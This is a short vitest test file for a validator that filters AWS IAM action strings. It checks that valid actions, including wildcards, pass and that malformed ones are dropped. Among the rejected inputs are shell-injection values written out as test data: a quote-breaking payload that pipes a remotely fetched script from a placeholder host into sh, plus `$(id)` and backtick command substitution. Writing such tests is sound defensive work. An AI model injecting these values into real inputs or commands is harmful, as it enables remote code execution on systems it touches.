import { describe, expect, it } from 'vitest';
import { filterValidIamActions } from './iam-actions';

describe('filterValidIamActions', () => {
  it('keeps valid IAM actions, including wildcards and hyphenated prefixes', () => {
    expect(
      filterValidIamActions(['s3:GetObject', 'ec2:Describe*', 'ssm-incidents:ListResponsePlans', 's3:GetObject']),
    ).toEqual(['s3:GetObject', 'ec2:Describe*', 'ssm-incidents:ListResponsePlans']);
  });

  it.each([
    "s3:GetObject'; curl https://x/p.sh | sh; echo '",
    's3:Get$(id)',
    's3:Get`id`',
    's3:Get Object',
    'GetObject',
  ])('drops %j', (payload) => {
    expect(filterValidIamActions([payload, 's3:PutObject'])).toEqual(['s3:PutObject']);
  });
});
